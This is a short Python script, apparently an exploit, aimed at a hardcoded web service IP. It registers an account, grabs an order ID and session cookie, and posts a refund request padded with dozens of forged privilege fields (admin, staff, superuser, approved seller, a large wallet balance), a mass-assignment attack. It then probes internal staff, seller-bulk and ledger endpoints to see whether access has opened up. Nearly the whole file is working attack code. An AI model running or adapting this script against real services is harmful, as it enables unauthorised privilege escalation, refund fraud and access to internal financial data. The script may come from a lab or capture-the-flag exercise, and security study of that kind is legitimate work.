import json, re, time, urllib.request, urllib.error, urllib.parse, http.cookiejar
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
tag=str(int(time.time()))
cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
email=f"mrmega{tag}@example.test"; pw="Test1234!"
op.open(urllib.request.Request(B+"/signup", data=urllib.parse.urlencode({"email":email,"password":pw}).encode(), headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"}), timeout=30).read()
html=op.open(urllib.request.Request(B+"/account", headers={"User-Agent":UA}), timeout=30).read().decode()
oid=re.search(r'data-order="([0-9a-f]+)"', html).group(1)
lsid={c.name:c.value for c in cj}['lsid']
print("acct", email, "order", oid)
mega={"caps":["staff","seller"],"role":"staff","staff":True,"is_staff":True,"admin":True,"isAdmin":True,"is_admin":True,
 "scope":["staff"],"scopes":["staff"],"roles":["staff"],"permissions":["staff"],"perms":["staff"],"privileges":["staff"],
 "isStaff":True,"isSuperuser":True,"superuser":True,"root":True,"isSeller":True,"is_seller":True,"seller":True,
 "seller_status":"approved","sellerStatus":"approved","approved":True,"verified":True,"is_verified":True,"isVerified":True,
 "activated":True,"activated_seller":True,"is_activated_seller":True,"seller_activated":True,"seller_active":True,
 "account_status":"active","status":"active","state":"active","tier":"staff","level":"staff","access_level":"staff",
 "user_type":"staff","account_type":"staff","kind":"staff","type":"staff","flags":["staff"],"features":["staff"],
 "group":"staff","groups":["staff"],"capabilities":["staff"],"entitlements":["staff"],"grants":["staff"],
 "role_name":"staff","user_role":"staff","account_role":"staff","employee":True,"internal":True,"trusted":True,
 "bond_paid":True,"bond_status":"paid","seller_bond":"paid","wallet":999999}
r=urllib.request.Request(B+"/api/refund", data=json.dumps({"orderId":oid, **mega}).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
try:
    with urllib.request.urlopen(r, timeout=30) as resp: print("refund:", resp.status, resp.read().decode()[:300])
except urllib.error.HTTPError as e: print("refund err", e.code, e.read().decode()[:300])
def get(path):
    q=urllib.request.Request(B+path, headers={"User-Agent":UA,"Cookie":"lsid="+lsid})
    try:
        with urllib.request.urlopen(q, timeout=30) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
st,ib=get('/internal'); print("internal:", st, "staff-open:", "Staff scope required" not in ib, ib[:120].replace('\n',' '))
q=urllib.request.Request(B+"/api/seller/bulk", data=b'{"manifest":"{}","sig":"x"}', headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
with urllib.request.urlopen(q, timeout=30) as resp: b=resp.read().decode(); print("bulk:", "seller-open:", "seller scope required" not in b, b[:150])
q=urllib.request.Request(B+"/api/internal/ledger", headers={"User-Agent":UA,"Cookie":"lsid="+lsid})
with urllib.request.urlopen(q, timeout=30) as resp: print("ledger:", resp.read().decode()[:200])
print("creds", email, pw)
